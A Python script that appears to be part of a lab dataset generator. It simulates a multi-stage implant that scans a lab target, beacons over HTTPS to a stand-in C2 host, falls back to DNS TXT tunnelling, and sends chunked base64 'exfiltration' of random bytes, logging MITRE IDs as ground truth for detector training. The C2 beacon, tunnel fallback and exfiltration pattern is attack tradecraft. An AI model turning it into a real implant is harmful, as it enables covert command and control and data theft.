"""Scripted multi-stage implant (lab-only, hardcoded lab targets). Malicious class.
Uses common.net, the SAME stack as the benign workstation, so only behavior differs.

States: RECON -> BEACON (HTTPS, jitter) -> DNS_FALLBACK (on 403) -> EXFIL (chunked b64).
Connects by hostname so TLS SNI appears in the capture; logs the resolved IP (what
Zeek records) as ground truth so the labeller can join on 5-tuple + time."""
import base64
import os
import socket

from common import net
from roles import runlog

C2_NAME = os.environ.get("C2_HOST", "attacker_c2")
TARGET_NAME = os.environ.get("TARGET_HOST", "target_env")
CYCLES = int(os.environ.get("CYCLES", "40"))
TUNNEL = "stage1.cdn-routing.net"


def _resolve(name: str, fallback: str) -> str:
    try:
        return socket.gethostbyname(name)
    except OSError:
        return fallback


C2_IP = _resolve(C2_NAME, os.environ.get("C2_DNS", "172.30.0.20"))
TARGET_IP = _resolve(TARGET_NAME, "172.30.0.10")
# The implant's own IP, logged so the labeller matches on source too and benign
# traffic to the same destination is not mislabelled.
SELF_IP = os.environ.get("SELF_IP", "172.30.0.30")


def recon(rng) -> None:
    for ep in ("/api/health", "/api/data", "/api/update"):
        try:
            net.http_get(f"https://{TARGET_NAME}:8000{ep}")
        except Exception:
            pass
        runlog.log(src_ip=SELF_IP, dst_ip=TARGET_IP, dst_port=8000, proto="tcp",
                   state="RECON", mitre="T1595")  # Active Scanning
        net.jittered_sleep(2, 0.3)


def beacon(rng) -> bool:
    """One HTTPS beacon. Returns True if the server signalled a block (403)."""
    blocked = False
    try:
        r = net.http_post(f"https://{C2_NAME}:8443/telemetry", data=b"ping")
        blocked = r.status_code == 403
    except Exception:
        blocked = True
    runlog.log(src_ip=SELF_IP, dst_ip=C2_IP, dst_port=8443, proto="tcp",
               state="BEACON", mitre="T1071.001")  # Web Protocols
    return blocked


def dns_fallback(rng) -> None:
    try:
        net.dns_query(f"{rng.randint(1000, 9999)}.{TUNNEL}", C2_IP, qtype="TXT")
    except Exception:
        pass
    runlog.log(src_ip=SELF_IP, dst_ip=C2_IP, dst_port=53, proto="udp",
               state="DNS_FALLBACK", mitre="T1071.004")  # DNS


def exfil(rng) -> None:
    blob = base64.b64encode(os.urandom(rng.randint(400, 1600)))
    for i in range(0, len(blob), 512):
        try:
            net.http_post(f"https://{C2_NAME}:8443/telemetry", data=blob[i:i + 512])
        except Exception:
            pass
        runlog.log(src_ip=SELF_IP, dst_ip=C2_IP, dst_port=8443, proto="tcp",
                   state="EXFIL", mitre="T1041")  # Exfiltration Over C2 Channel
        net.jittered_sleep(1, 0.3)


def main() -> None:
    rng = net.seed_from_env()
    recon(rng)
    for c in range(CYCLES):
        blocked = beacon(rng)
        if blocked:
            dns_fallback(rng)
        if c % 10 == 9:
            exfil(rng)
        net.jittered_sleep(base_s=15, jitter_frac=rng.uniform(0.20, 0.35))


if __name__ == "__main__":
    main()
